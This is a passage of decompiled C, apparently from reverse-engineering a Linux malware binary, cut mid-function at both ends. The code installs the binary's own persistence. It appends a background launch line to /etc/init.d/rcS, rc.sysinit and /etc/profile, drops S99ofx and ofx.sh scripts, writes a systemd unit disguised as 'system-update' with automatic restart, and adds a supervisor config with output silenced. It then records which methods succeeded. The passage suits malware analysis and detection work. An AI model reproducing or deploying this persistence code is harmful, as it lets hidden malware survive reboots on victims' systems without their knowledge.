              thunk_FUN_000623e0(iVar11);
              bVar5 = 1;
              if (iVar23 != 0) goto LAB_0004bf20;
            }
            local_5128[0] = 0;
            iVar11 = FUN_0004da10(&local_2028,local_5128);
            if (iVar11 == 0) {
LAB_0004bee0:
              bVar5 = FUN_0004d75c(&local_2028,&local_3128,0x1ed);
            }
            else {
              iVar23 = FUN_0006a570(iVar11,&DAT_0008ede8);
              if (iVar23 == 0) {
                iVar23 = FUN_0006a570(iVar11,"exit 0");
                if (iVar23 == 0) {
                  thunk_FUN_000623e0(iVar11);
                  goto LAB_0004bee0;
                }
                local_71a8 = FUN_0006a0a8(&local_3128);
                iVar17 = local_5128[0];
                iVar20 = thunk_FUN_00062e90(local_71a8 + local_5128[0] + 1);
                if (iVar20 == 0) {
                  thunk_FUN_000623e0(iVar11);
                  bVar5 = 0;
                }
                else {
                  iVar28 = iVar23 - iVar11;
                  FUN_00037950(iVar20,iVar11,iVar28);
                  FUN_00037950(iVar20 + iVar28,&local_3128,local_71a8);
                  FUN_00037950(iVar20 + iVar28 + local_71a8,iVar23,iVar17 - iVar28);
                  *(undefined1 *)(iVar20 + iVar17 + local_71a8) = 0;
                  iVar23 = FUN_000659dc(&local_2028,&local_1028);
                  uVar26 = CONCAT21(uStack_1017,cStack_1018);
                  FUN_0004dafc(&local_2028);
                  uVar26 = uVar26 & 0xfff;
                  if (iVar23 != 0) {
                    uVar26 = 0x1ed;
                  }
                  bVar5 = FUN_0004dbb4(&local_2028,iVar20,local_5128[0] + local_71a8,uVar26);
                  thunk_FUN_000623e0(iVar20);
                  thunk_FUN_000623e0(iVar11);
                }
              }
              else {
                thunk_FUN_000623e0(iVar11);
                bVar5 = 1;
              }
            }
          }
          else {
            bVar5 = FUN_0004d75c(&local_2028,&local_3128,0x1ed);
          }
LAB_0004bf20:
          bVar21 = bVar5 | bVar21;
        }
      }
    }
LAB_0004bb84:
    iVar11 = 1;
    bVar30 = false;
  } while (bVar31);
  FUN_000665b4(&local_3128,0x1028,"\n%s >/dev/null 2>&1 &\n",&DAT_0008ede8,pcVar32);
  if (DAT_0008fde8 == '\0') {
    local_2028._0_1_ = s__etc_init_d_rcS_00015a40[0];
    local_2028._1_1_ = s__etc_init_d_rcS_00015a40[1];
    local_2028._2_1_ = s__etc_init_d_rcS_00015a40[2];
    local_2028._3_1_ = s__etc_init_d_rcS_00015a40[3];
    local_2028._4_1_ = s__etc_init_d_rcS_00015a40[4];
    local_2028._5_1_ = s__etc_init_d_rcS_00015a40[5];
    local_2028._6_1_ = s__etc_init_d_rcS_00015a40[6];
    local_2028._7_1_ = s__etc_init_d_rcS_00015a40[7];
    local_2020 = (undefined2)s__etc_init_d_rcS_00015a40._8_8_;
    uStack_201e = SUB82(s__etc_init_d_rcS_00015a40._8_8_,2);
    uStack_201c = SUB84(s__etc_init_d_rcS_00015a40._8_8_,4);
  }
  else {
    pcVar32 = "/etc/init.d/rcS";
    FUN_000665b4(&local_2028,0x1000,&DAT_00012b05,&DAT_0008fde8,"/etc/init.d/rcS");
  }
  puVar14 = (ulonglong *)FUN_0006a3cc(&local_2028);
  bVar5 = 0;
  if (puVar14 != (ulonglong *)0x0) {
    if (puVar14 == &local_2028) {
      iVar11 = 1;
      local_4128[0] = CONCAT31(local_4128[0]._1_3_,0x2f);
    }
    else {
      iVar11 = (int)puVar14 - (int)&local_2028;
      if (0x1000 < iVar11 + 1U) goto LAB_0004c04c;
      FUN_00037950(local_4128,&local_2028,iVar11);
    }
    bVar5 = 0;
    *(undefined1 *)((int)local_4128 + iVar11) = 0;
    uVar15 = FUN_000659dc(local_4128,&local_1028);
    bVar30 = uVar15 == 0;
    if (bVar30) {
      uVar15 = CONCAT21(uStack_1017,cStack_1018) & 0xf000;
    }
    if ((bVar30 && uVar15 == 0x4000) &&
       (iVar11 = FUN_0006a0a8(local_4128), 0xffffefff < iVar11 - 0xff0U)) {
      pcVar32 = (char *)FUN_0006b8ac();
      FUN_000665b4(&local_1028,0x1000,"%s/.ofxp%u",local_4128,pcVar32);
      iVar11 = FUN_00061e70(&local_1028,0xc1,0x180);
      if (iVar11 != -1 && iVar11 + 1 < 0 == SCARRY4(iVar11,1)) {
        FUN_0006b6d4();
        FUN_0006ba34(&local_1028);
        bVar5 = FUN_0004d75c(&local_2028,&local_3128,0x1ed);
      }
    }
  }
LAB_0004c04c:
  if (DAT_0008fde8 == '\0') {
    local_2028 = CONCAT26(s_c_d_rcS_00015a56._0_2_,_DAT_00015a50);
    *(ulonglong *)((uint)&local_2028 | 6) =
         CONCAT62(s_c_d_rcS_00015a56._2_6_,s_c_d_rcS_00015a56._0_2_);
  }
  else {
    pcVar32 = "/etc/rc.d/rcS";
    FUN_000665b4(&local_2028,0x1000,&DAT_00012b05,&DAT_0008fde8,&DAT_00015a50);
  }
  puVar14 = (ulonglong *)FUN_0006a3cc(&local_2028);
  if (puVar14 != (ulonglong *)0x0) {
    if (puVar14 == &local_2028) {
      iVar11 = 1;
      local_4128[0] = CONCAT31(local_4128[0]._1_3_,0x2f);
    }
    else {
      iVar11 = (int)puVar14 - (int)&local_2028;
      if (0x1000 < iVar11 + 1U) goto LAB_0004c1f0;
      FUN_00037950(local_4128,&local_2028,iVar11);
    }
    *(undefined1 *)((int)local_4128 + iVar11) = 0;
    iVar11 = FUN_000659dc(local_4128,&local_1028);
    if (((iVar11 == 0) && ((uStack_1017 & 0xf0) == 0x40)) &&
       (iVar11 = FUN_0006a0a8(local_4128), 0xffffefff < iVar11 - 0xff0U)) {
      pcVar32 = (char *)FUN_0006b8ac();
      FUN_000665b4(&local_1028,0x1000,"%s/.ofxp%u",local_4128,pcVar32);
      iVar11 = FUN_00061e70(&local_1028,0xc1,0x180);
      if (-1 < iVar11) {
        FUN_0006b6d4();
        FUN_0006ba34(&local_1028);
        bVar6 = FUN_0004d75c(&local_2028,&local_3128,0x1ed);
        bVar5 = bVar6 | bVar5;
      }
    }
  }
LAB_0004c1f0:
  if (DAT_0008fde8 == '\0') {
    local_2028._0_1_ = s__etc_init_d_rc_sysinit_000158e8[0];
    local_2028._1_1_ = s__etc_init_d_rc_sysinit_000158e8[1];
    local_2028._2_1_ = s__etc_init_d_rc_sysinit_000158e8[2];
    local_2028._3_1_ = s__etc_init_d_rc_sysinit_000158e8[3];
    local_2028._4_1_ = s__etc_init_d_rc_sysinit_000158e8[4];
    local_2028._5_1_ = s__etc_init_d_rc_sysinit_000158e8[5];
    local_2028._6_1_ = s__etc_init_d_rc_sysinit_000158e8[6];
    local_2028._7_1_ = s__etc_init_d_rc_sysinit_000158e8[7];
    local_2020 = (undefined2)s__etc_init_d_rc_sysinit_000158e8._8_7_;
    uStack_201e = SUB72(s__etc_init_d_rc_sysinit_000158e8._8_7_,2);
    uStack_201c = CONCAT13(s__etc_init_d_rc_sysinit_000158e8[0xf],
                           SUB73(s__etc_init_d_rc_sysinit_000158e8._8_7_,4));
    acStack_2018[0] = s__etc_init_d_rc_sysinit_000158e8[0x10];
    acStack_2018[1] = s__etc_init_d_rc_sysinit_000158e8[0x11];
    acStack_2018[2] = s__etc_init_d_rc_sysinit_000158e8[0x12];
    acStack_2018[3] = s__etc_init_d_rc_sysinit_000158e8[0x13];
    acStack_2018[4] = s__etc_init_d_rc_sysinit_000158e8[0x14];
    acStack_2018[5] = s__etc_init_d_rc_sysinit_000158e8[0x15];
    acStack_2018[6] = s__etc_init_d_rc_sysinit_000158e8[0x16];
  }
  else {
    pcVar32 = "/etc/init.d/rc.sysinit";
    FUN_000665b4(&local_2028,0x1000,&DAT_00012b05,&DAT_0008fde8,"/etc/init.d/rc.sysinit");
  }
  puVar14 = (ulonglong *)FUN_0006a3cc(&local_2028);
  if (puVar14 != (ulonglong *)0x0) {
    if (puVar14 == &local_2028) {
      iVar11 = 1;
      local_4128[0] = CONCAT31(local_4128[0]._1_3_,0x2f);
    }
    else {
      iVar11 = (int)puVar14 - (int)&local_2028;
      if (0x1000 < iVar11 + 1U) goto LAB_0004c388;
      FUN_00037950(local_4128,&local_2028,iVar11);
    }
    *(undefined1 *)((int)local_4128 + iVar11) = 0;
    iVar11 = FUN_000659dc(local_4128,&local_1028);
    if (((iVar11 == 0) && ((uStack_1017 & 0xf0) == 0x40)) &&
       (iVar11 = FUN_0006a0a8(local_4128), 0xffffefff < iVar11 - 0xff0U)) {
      pcVar32 = (char *)FUN_0006b8ac();
      FUN_000665b4(&local_1028,0x1000,"%s/.ofxp%u",local_4128,pcVar32);
      iVar11 = FUN_00061e70(&local_1028,0xc1,0x180);
      if (-1 < iVar11) {
        FUN_0006b6d4();
        FUN_0006ba34(&local_1028);
        bVar6 = FUN_0004d75c(&local_2028,&local_3128,0x1ed);
        bVar5 = bVar6 | bVar5;
      }
    }
  }
LAB_0004c388:
  FUN_000665b4(&local_3128,0x1028,"\n%s >/dev/null 2>&1 &\n",&DAT_0008ede8,pcVar32);
  if (DAT_0008fde8 == '\0') {
    local_2028 = CONCAT17(s__etc_profile_d_000159a0[7],s__etc_profile_d_000159a0._0_7_);
    *(ulonglong *)((uint)&local_2028 | 7) =
         CONCAT71(s__etc_profile_d_000159a0._8_7_,s__etc_profile_d_000159a0[7]);
  }
  else {
    pcVar32 = "/etc/profile.d";
    FUN_000665b4(&local_2028,0x1000,&DAT_00012b05,&DAT_0008fde8,"/etc/profile.d");
  }
  uVar15 = FUN_000659dc(&local_2028,&local_1028);
  bVar30 = uVar15 == 0;
  bVar6 = 0;
  if (bVar30) {
    uVar15 = CONCAT21(uStack_1017,cStack_1018) & 0xf000;
  }
  if ((bVar30 && uVar15 == 0x4000) &&
     (iVar11 = FUN_0006a0a8(&local_2028), 0xffffefff < iVar11 - 0xff0U)) {
    pcVar32 = (char *)FUN_0006b8ac();
    FUN_000665b4(&local_1028,0x1000,"%s/.ofxp%u",&local_2028,pcVar32);
    iVar11 = FUN_00061e70(&local_1028,0xc1,0x180);
    if (iVar11 != -1 && iVar11 + 1 < 0 == SCARRY4(iVar11,1)) {
      FUN_0006b6d4();
      FUN_0006ba34(&local_1028);
      FUN_000665b4(&local_1028,0x1000,"%s/ofx.sh",&local_2028,pcVar32);
      bVar6 = FUN_0004d75c(&local_1028,&local_3128,0x1a4);
    }
  }
  if (DAT_0008fde8 == '\0') {
    local_1028 = CONCAT35(s__etc_profile_00015968._5_3_,s__etc_profile_00015968._0_5_);
    *(ulonglong *)((uint)&local_1028 | 5) =
         CONCAT53(s__etc_profile_00015968._8_5_,s__etc_profile_00015968._5_3_);
  }
  else {
    pcVar32 = "/etc/profile";
    FUN_000665b4(&local_1028,0x1000,&DAT_00012b05,&DAT_0008fde8,"/etc/profile");
  }
  iVar11 = FUN_0006b6ac(&local_1028,0);
  if (iVar11 == 0) {
    bVar7 = FUN_0004d75c(&local_1028,&local_3128,0x1a4);
    bVar6 = bVar6 | bVar7;
  }
  FUN_000665b4(&local_3128,0x1040,"#!/bin/sh\n%s >/dev/null 2>&1 &\n",&DAT_0008ede8,pcVar32);
  if (DAT_0008fde8 == '\0') {
    local_2020 = 0x2e74;
    uStack_201e = 100;
    local_2028._0_1_ = s__etc_init_d_00015978[0];
    local_2028._1_1_ = s__etc_init_d_00015978[1];
    local_2028._2_1_ = s__etc_init_d_00015978[2];
    local_2028._3_1_ = s__etc_init_d_00015978[3];
    local_2028._4_1_ = s__etc_init_d_00015978[4];
    local_2028._5_1_ = s__etc_init_d_00015978[5];
    local_2028._6_1_ = s__etc_init_d_00015978[6];
    local_2028._7_1_ = s__etc_init_d_00015978[7];
  }
  else {
    pcVar32 = "/etc/init.d";
    FUN_000665b4(&local_2028,0x1000,&DAT_00012b05,&DAT_0008fde8,"/etc/init.d");
  }
  uVar15 = FUN_000659dc(&local_2028,&local_1028);
  bVar30 = uVar15 == 0;
  bVar7 = 0;
  if (bVar30) {
    uVar15 = CONCAT21(uStack_1017,cStack_1018) & 0xf000;
  }
  if ((bVar30 && uVar15 == 0x4000) &&
     (iVar11 = FUN_0006a0a8(&local_2028), 0xffffefff < iVar11 - 0xff0U)) {
    pcVar32 = (char *)FUN_0006b8ac();
    FUN_000665b4(&local_1028,0x1000,"%s/.ofxp%u",&local_2028,pcVar32);
    iVar11 = FUN_00061e70(&local_1028,0xc1,0x180);
    if (iVar11 != -1 && iVar11 + 1 < 0 == SCARRY4(iVar11,1)) {
      FUN_0006b6d4();
      FUN_0006ba34(&local_1028);
      FUN_000665b4(&local_1028,0x1000,"%s/S99ofx",&local_2028,pcVar32);
      uVar24 = FUN_0006a0a8(&local_3128);
      bVar7 = FUN_0004dbb4(&local_1028,&local_3128,uVar24,0x1ed);
    }
  }
  if (DAT_0008fde8 == '\0') {
    local_2020 = 100;
    local_2028._0_1_ = s__etc_rc_d_000159c8[0];
    local_2028._1_1_ = s__etc_rc_d_000159c8[1];
    local_2028._2_1_ = s__etc_rc_d_000159c8[2];
    local_2028._3_1_ = s__etc_rc_d_000159c8[3];
    local_2028._4_1_ = s__etc_rc_d_000159c8[4];
    local_2028._5_1_ = s__etc_rc_d_000159c8[5];
    local_2028._6_1_ = s__etc_rc_d_000159c8[6];
    local_2028._7_1_ = s__etc_rc_d_000159c8[7];
  }
  else {
    pcVar32 = "/etc/rc.d";
    FUN_000665b4(&local_2028,0x1000,&DAT_00012b05,&DAT_0008fde8,"/etc/rc.d");
  }
  uVar15 = FUN_000659dc(&local_2028,&local_1028);
  bVar30 = uVar15 == 0;
  if (bVar30) {
    uVar15 = CONCAT21(uStack_1017,cStack_1018) & 0xf000;
  }
  if ((bVar30 && uVar15 == 0x4000) &&
     (iVar11 = FUN_0006a0a8(&local_2028), 0xffffefff < iVar11 - 0xff0U)) {
    pcVar32 = (char *)FUN_0006b8ac();
    FUN_000665b4(&local_1028,0x1000,"%s/.ofxp%u",&local_2028,pcVar32);
    iVar11 = FUN_00061e70(&local_1028,0xc1,0x180);
    if (iVar11 != -1 && iVar11 + 1 < 0 == SCARRY4(iVar11,1)) {
      FUN_0006b6d4();
      FUN_0006ba34(&local_1028);
      FUN_000665b4(&local_1028,0x1000,"%s/S99ofx",&local_2028,pcVar32);
      uVar24 = FUN_0006a0a8(&local_3128);
      bVar8 = FUN_0004dbb4(&local_1028,&local_3128,uVar24,0x1ed);
      bVar7 = bVar7 | bVar8;
    }
  }
  if (DAT_0008fde8 == '\0') {
    local_1028._0_1_ = s__etc_systemd_system_00015950[0];
    local_1028._1_1_ = s__etc_systemd_system_00015950[1];
    local_1028._2_1_ = s__etc_systemd_system_00015950[2];
    local_1028._3_1_ = s__etc_systemd_system_00015950[3];
    local_1028._4_1_ = s__etc_systemd_system_00015950[4];
    local_1028._5_1_ = s__etc_systemd_system_00015950[5];
    local_1028._6_1_ = s__etc_systemd_system_00015950[6];
    local_1028._7_1_ = s__etc_systemd_system_00015950[7];
    cStack_1020 = (char)s__etc_systemd_system_00015950._8_8_;
    local_101f = SUB86(s__etc_systemd_system_00015950._8_8_,1);
    cStack_1019 = SUB81(s__etc_systemd_system_00015950._8_8_,7);
    cStack_1018 = 't';
    uStack_1017 = 0x6d65;
    uStack_1015 = uStack_1015 & 0xffffff00;
  }
  else {
    pcVar32 = "/etc/systemd/system";
    FUN_000665b4(&local_1028,0x1000,&DAT_00012b05,&DAT_0008fde8,"/etc/systemd/system");
  }
  uVar15 = FUN_000659dc(&local_1028,&local_3128);
  bVar31 = uVar15 == 0;
  bVar30 = false;
  if (bVar31) {
    uVar15 = local_3118 & 0xf000;
  }
  if ((bVar31 && uVar15 == 0x4000) &&
     (iVar11 = FUN_0006a0a8(&local_1028), 0xffffefff < iVar11 - 0xff0U)) {
    pcVar32 = (char *)FUN_0006b8ac();
    FUN_000665b4(&local_3128,0x1000,"%s/.ofxp%u",&local_1028,pcVar32);
    iVar11 = FUN_00061e70(&local_3128,0xc1,0x180);
    if (iVar11 != -1 && iVar11 + 1 < 0 == SCARRY4(iVar11,1)) {
      FUN_0006b6d4();
      FUN_0006ba34(&local_3128);
      FUN_000665b4(&local_2028,0x1000,"%s/ofx.service",&local_1028,pcVar32);
      FUN_000665b4(&local_3128,0x1100,
                   "[Unit]\nDescription=system-update\nAfter=network.target\n\n[Service]\nType=simple\nExecStart=%s\nRestart=always\nRestartSec=30\n\n[Install]\nWantedBy=multi-user.target\n"
                   ,&DAT_0008ede8);
      uVar24 = FUN_0006a0a8(&local_3128);
      iVar11 = FUN_0004dbb4(&local_2028,&local_3128,uVar24,0x1a4);
      bVar30 = false;
      if (iVar11 != 0) {
        FUN_000665b4(local_4128,0x1000,"%s/multi-user.target.wants",&local_1028);
        iVar11 = FUN_000659b0(local_4128);
        if (iVar11 != 0) {
          piVar19 = (int *)FUN_00061db4();
          bVar30 = false;
          if (*piVar19 != 0x11) goto LAB_0004c698;
        }
        FUN_000665b4(local_5128,0x1000,"%s/ofx.service",local_4128);
        FUN_0006ba34(local_5128);
        iVar11 = FUN_0006ba00(local_5128);
        bVar30 = iVar11 == 0;
      }
    }
  }
LAB_0004c698:
  if (DAT_0008fde8 == '\0') {
    local_1028._0_1_ = s__etc_supervisor_conf_d_00015988[0];
    local_1028._1_1_ = s__etc_supervisor_conf_d_00015988[1];
    local_1028._2_1_ = s__etc_supervisor_conf_d_00015988[2];
    local_1028._3_1_ = s__etc_supervisor_conf_d_00015988[3];
    local_1028._4_1_ = s__etc_supervisor_conf_d_00015988[4];
    local_1028._5_1_ = s__etc_supervisor_conf_d_00015988[5];
    local_1028._6_1_ = s__etc_supervisor_conf_d_00015988[6];
    local_1028._7_1_ = s__etc_supervisor_conf_d_00015988[7];
    cStack_1020 = (char)s__etc_supervisor_conf_d_00015988._8_7_;
    local_101f = SUB76(s__etc_supervisor_conf_d_00015988._8_7_,1);
    cStack_1019 = s__etc_supervisor_conf_d_00015988[0xf];
    cStack_1018 = (char)s__etc_supervisor_conf_d_00015988._16_7_;
    uStack_1017 = SUB72(s__etc_supervisor_conf_d_00015988._16_7_,1);
    uStack_1015 = SUB74(s__etc_supervisor_conf_d_00015988._16_7_,3);
  }
  else {
    pcVar32 = "/etc/supervisor/conf.d";
    FUN_000665b4(&local_1028,0x1000,&DAT_00012b05,&DAT_0008fde8,"/etc/supervisor/conf.d");
  }
  uVar15 = FUN_000659dc(&local_1028,&local_3128);
  bVar31 = uVar15 == 0;
  if (bVar31) {
    uVar15 = local_3118 & 0xf000;
  }
  if ((bVar31 && uVar15 == 0x4000) &&
     (iVar11 = FUN_0006a0a8(&local_1028), 0xffffefff < iVar11 - 0xff0U)) {
    pcVar32 = (char *)FUN_0006b8ac();
    FUN_000665b4(&local_3128,0x1000,"%s/.ofxp%u",&local_1028,pcVar32);
    iVar11 = FUN_00061e70(&local_3128,0xc1,0x180);
    if (iVar11 == -1 || iVar11 + 1 < 0 != SCARRY4(iVar11,1)) goto LAB_0004c724;
LAB_0004cdc4:
    FUN_0006b6d4();
    FUN_0006ba34(&local_3128);
    FUN_000665b4(&local_2028,0x1000,"%s/ofx.conf",&local_1028);
    FUN_000665b4(&local_3128,0x10c0,
                 "[program:ofx]\ncommand=%s\nautostart=true\nautorestart=true\nstartsecs=10\nredirect_stderr=true\nstdout_logfile=/dev/null\n"
                 ,&DAT_0008ede8);
    uVar24 = FUN_0006a0a8(&local_3128);
    local_71a8._0_1_ = FUN_0004dbb4(&local_2028,&local_3128,uVar24,0x1a4);
    local_71a4 = 1;
  }
  else {
LAB_0004c724:
    if (DAT_0008fde8 == '\0') {
      local_1028._0_1_ = s__etc_supervisord_d_000159b0[0];
      local_1028._1_1_ = s__etc_supervisord_d_000159b0[1];
      local_1028._2_1_ = s__etc_supervisord_d_000159b0[2];
      local_1028._3_1_ = s__etc_supervisord_d_000159b0[3];
      local_1028._4_1_ = s__etc_supervisord_d_000159b0[4];
      local_1028._5_1_ = s__etc_supervisord_d_000159b0[5];
      local_1028._6_1_ = s__etc_supervisord_d_000159b0[6];
      local_1028._7_1_ = s__etc_supervisord_d_000159b0[7];
      cStack_1020 = (char)s__etc_supervisord_d_000159b0._8_8_;
      local_101f = SUB86(s__etc_supervisord_d_000159b0._8_8_,1);
      cStack_1019 = 'd';
      cStack_1018 = '.';
      uStack_1017 = 100;
    }
    else {
      pcVar32 = "/etc/supervisord.d";
      FUN_000665b4(&local_1028,0x1000,&DAT_00012b05,&DAT_0008fde8,"/etc/supervisord.d");
    }
    uVar15 = FUN_000659dc(&local_1028,&local_3128);
    bVar31 = uVar15 == 0;
    if (bVar31) {
      uVar15 = local_3118 & 0xf000;
    }
    if ((bVar31 && uVar15 == 0x4000) &&
       (iVar11 = FUN_0006a0a8(&local_1028), 0xffffefff < iVar11 - 0xff0U)) {
      pcVar32 = (char *)FUN_0006b8ac();
      FUN_000665b4(&local_3128,0x1000,"%s/.ofxp%u",&local_1028,pcVar32);
      iVar11 = FUN_00061e70(&local_3128,0xc1,0x180);
      if (iVar11 != -1 && iVar11 + 1 < 0 == SCARRY4(iVar11,1)) goto LAB_0004cdc4;
    }
    local_71a4 = 0;
  }
  bVar4 = DAT_00092249;
  bVar8 = DAT_00092248;
  FUN_000665b4(&local_3128,0x1000,&DAT_000124c9,"/dev/shm",pcVar32);
  bVar31 = true;
  iVar11 = FUN_0006b6ac(&local_3128,1);
  if (iVar11 != 0) {
    FUN_000665b4(&local_3128,0x1000,&DAT_000124c9,&DAT_00013061);
    bVar31 = true;
    iVar11 = FUN_0006b6ac(&local_3128,1);
    if (iVar11 != 0) {
      FUN_000665b4(&local_3128,0x1000,&DAT_000124c9,&DAT_00012eda);
      bVar31 = true;
      iVar11 = FUN_0006b6ac(&local_3128,1);
      if (iVar11 != 0) {
        FUN_000665b4(&local_3128,0x1000,&DAT_000124c9,&DAT_00012ed6);
        iVar11 = FUN_0006b6ac(&local_3128,1);
        bVar31 = iVar11 == 0;
      }
    }
  }
  if ((DAT_0009224a == '\x01') && (DAT_00090de8 != '\0')) {
    FUN_0004d610(&DAT_00090de8,0);
    DAT_00090de8 = '\0';
    DAT_0009224a = '\0';
  }
  piVar19 = (int *)thunk_FUN_00062e90(0xc);
  if (piVar19 != (int *)0x0) {
    *piVar19 = 0;
    iVar11 = 1;
    piVar19[1] = 0;
    piVar19[2] = 0;
    puVar12 = (undefined1 *)thunk_FUN_00062e90(1);
    if (puVar12 == (undefined1 *)0x0) {
      iVar11 = piVar19[2];
    }
    else {
      *piVar19 = (int)puVar12;
      *puVar12 = 10;
      piVar19[2] = 1;
    }
    iVar11 = FUN_00063d08(*piVar19,iVar11 + 8);
    if (iVar11 == 0) {
      iVar11 = *piVar19;
      iVar23 = piVar19[2];
    }
    else {
      iVar23 = piVar19[2];
      *piVar19 = iVar11;
      puVar22 = (undefined4 *)(iVar11 + iVar23);
      *puVar22 = 0x4000000;
      iVar23 = iVar23 + 8;
      puVar22[1] = 0x6e6f7263;
      piVar19[2] = iVar23;
    }
    iVar11 = FUN_00063d08(iVar11,iVar23 + 1);
    iVar23 = piVar19[2];
    if (iVar11 != 0) {
      *piVar19 = iVar11;
      *(byte *)(iVar11 + iVar23) = bVar8 & bVar2;
      iVar23 = iVar23 + 1;
      piVar19[2] = iVar23;
    }
    iVar11 = FUN_00063d08(*piVar19,iVar23 + 0xb);
    if (iVar11 == 0) {
      iVar11 = *piVar19;
      iVar23 = piVar19[2];
    }
    else {
      iVar23 = piVar19[2];
      *piVar19 = iVar11;
      puVar22 = (undefined4 *)(iVar11 + iVar23);
      *puVar22 = 0x7000000;
      iVar23 = iVar23 + 0xb;
      puVar22[1] = 0x74696e69;
      *(undefined4 *)((int)puVar22 + 7) = 0x62617474;
      piVar19[2] = iVar23;
    }
    iVar11 = FUN_00063d08(iVar11,iVar23 + 1);
    iVar23 = piVar19[2];
    if (iVar11 != 0) {
      *piVar19 = iVar11;
      *(byte *)(iVar11 + iVar23) = bVar9 & bVar8;
      iVar23 = iVar23 + 1;
      piVar19[2] = iVar23;
    }
    iVar11 = FUN_00063d08(*piVar19,iVar23 + 0xc);
    if (iVar11 == 0) {
      iVar11 = *piVar19;
      iVar23 = piVar19[2];
    }
    else {
      iVar23 = piVar19[2];
      *piVar19 = iVar11;
      puVar22 = (undefined4 *)(iVar11 + iVar23);
      *puVar22 = 0x8000000;
      iVar23 = iVar23 + 0xc;
      puVar22[2] = 0x6c61636f;
      puVar22[1] = 0x6c2e6372;
      piVar19[2] = iVar23;
    }
    iVar11 = FUN_00063d08(iVar11,iVar23 + 1);
    iVar23 = piVar19[2];
    if (iVar11 != 0) {
      *piVar19 = iVar11;
      *(byte *)(iVar11 + iVar23) = bVar8 & bVar21;
      iVar23 = iVar23 + 1;
      piVar19[2] = iVar23;
    }
    iVar11 = FUN_00063d08(*piVar19,iVar23 + 7);
    if (iVar11 == 0) {
      iVar11 = *piVar19;
      iVar23 = piVar19[2];
    }
    else {
      iVar23 = piVar19[2];
      *piVar19 = iVar11;
      puVar22 = (undefined4 *)(iVar11 + iVar23);
      *puVar22 = 0x3000000;
      iVar23 = iVar23 + 7;
      *(undefined2 *)(puVar22 + 1) = 0x6372;
      *(undefined1 *)((int)puVar22 + 6) = 0x53;
      piVar19[2] = iVar23;
    }
    iVar11 = FUN_00063d08(iVar11,iVar23 + 1);
    iVar23 = piVar19[2];
    if (iVar11 != 0) {
      *piVar19 = iVar11;
      *(byte *)(iVar11 + iVar23) = bVar8 & bVar5;
      iVar23 = iVar23 + 1;
    }
    if (iVar11 != 0) {
      piVar19[2] = iVar23;
    }
    iVar11 = FUN_00063d08(*piVar19,iVar23 + 0xb);
    if (iVar11 == 0) {
      iVar11 = *piVar19;
      iVar23 = piVar19[2];
    }
    else {
      iVar23 = piVar19[2];
      *piVar19 = iVar11;
      puVar22 = (undefined4 *)(iVar11 + iVar23);
      *puVar22 = 0x7000000;
      iVar23 = iVar23 + 0xb;
      puVar22[1] = 0x666f7270;
      *(undefined4 *)((int)puVar22 + 7) = 0x656c6966;
      piVar19[2] = iVar23;
    }
    iVar11 = FUN_00063d08(iVar11,iVar23 + 1);
    iVar23 = piVar19[2];
    if (iVar11 != 0) {
      *piVar19 = iVar11;
      *(byte *)(iVar11 + iVar23) = bVar6 & bVar8;
      iVar23 = iVar23 + 1;
    }
    if (iVar11 != 0) {
      piVar19[2] = iVar23;
    }
    iVar11 = FUN_00063d08(*piVar19,iVar23 + 9);
    if (iVar11 == 0) {
      iVar11 = *piVar19;
      iVar23 = piVar19[2];
    }
    else {
      iVar23 = piVar19[2];
      *piVar19 = iVar11;
      puVar22 = (undefined4 *)(iVar11 + iVar23);
      *puVar22 = 0x5000000;
      iVar23 = iVar23 + 9;
      puVar22[1] = 0x74696e69;
      *(undefined1 *)(puVar22 + 2) = 100;
      piVar19[2] = iVar23;
    }
    iVar11 = FUN_00063d08(iVar11,iVar23 + 1);
    iVar23 = piVar19[2];
    if (iVar11 != 0) {
      *piVar19 = iVar11;
      *(byte *)(iVar11 + iVar23) = bVar7 & bVar8;
      iVar23 = iVar23 + 1;
    }
    if (iVar11 != 0) {
      piVar19[2] = iVar23;
    }
    iVar11 = FUN_00063d08(*piVar19,iVar23 + 0xb);
    if (iVar11 == 0) {
      iVar11 = *piVar19;
      iVar23 = piVar19[2];
    }
    else {
      iVar23 = piVar19[2];
      *piVar19 = iVar11;
      puVar22 = (undefined4 *)(iVar11 + iVar23);
      *puVar22 = 0x7000000;
      iVar23 = iVar23 + 0xb;
      puVar22[1] = 0x74737973;
      *(undefined4 *)((int)puVar22 + 7) = 0x646d6574;
      piVar19[2] = iVar23;
    }
    iVar11 = FUN_00063d08(iVar11,iVar23 + 1);
    iVar23 = piVar19[2];
    if (iVar11 != 0) {
      *piVar19 = iVar11;
      *(byte *)(iVar11 + iVar23) = bVar8 & bVar30;
      iVar23 = iVar23 + 1;
    }
    if (iVar11 != 0) {
      piVar19[2] = iVar23;
    }
    iVar11 = FUN_00063d08(*piVar19,iVar23 + 0xe);
    uVar3 = s_supervisor_00015930._0_8_;
    if (iVar11 == 0) {
      iVar11 = *piVar19;
      iVar23 = piVar19[2];
    }
    else {
      iVar23 = piVar19[2];
      *piVar19 = iVar11;
      puVar22 = (undefined4 *)(iVar11 + iVar23);
      *puVar22 = 0xa000000;
      iVar23 = iVar23 + 0xe;
      *(undefined8 *)(puVar22 + 1) = uVar3;
      *(undefined2 *)(puVar22 + 3) = 0x726f;
      piVar19[2] = iVar23;
    }
    iVar11 = FUN_00063d08(iVar11,iVar23 + 1);
    iVar23 = piVar19[2];
    if (iVar11 != 0) {
      *piVar19 = iVar11;
      *(byte *)(iVar11 + iVar23) = local_71a4 & (byte)local_71a8 & bVar8;
      iVar23 = iVar23 + 1;
      piVar19[2] = iVar23;
    }
    iVar11 = FUN_00063d08(*piVar19,iVar23 + 0xb);
    if (iVar11 == 0) {
      iVar11 = *piVar19;
      iVar23 = piVar19[2];
    }
    else {
      iVar23 = piVar19[2];
      *piVar19 = iVar11;
      puVar22 = (undefined4 *)(iVar11 + iVar23);
      *puVar22 = 0x7000000;
      iVar23 = iVar23 + 0xb;
      puVar22[1] = 0x7265766f;
      *(undefined4 *)((int)puVar22 + 7) = 0x79616c72;
      piVar19[2] = iVar23;
    }
    iVar11 = FUN_00063d08(iVar11,iVar23 + 1);
    iVar23 = piVar19[2];
    if (iVar11 != 0) {
      *piVar19 = iVar11;
      *(byte *)(iVar11 + iVar23) = bVar8 & bVar4;
      iVar23 = iVar23 + 1;
      piVar19[2] = iVar23;
    }
    iVar11 = FUN_00063d08(*piVar19,iVar23 + 7);
    if (iVar11 == 0) {
      iVar11 = *piVar19;
      iVar23 = piVar19[2];
    }
    else {
      iVar23 = piVar19[2];
      *piVar19 = iVar11;
      puVar22 = (undefined4 *)(iVar11 + iVar23);
      *puVar22 = 0x3000000;
      iVar23 = iVar23 + 7;
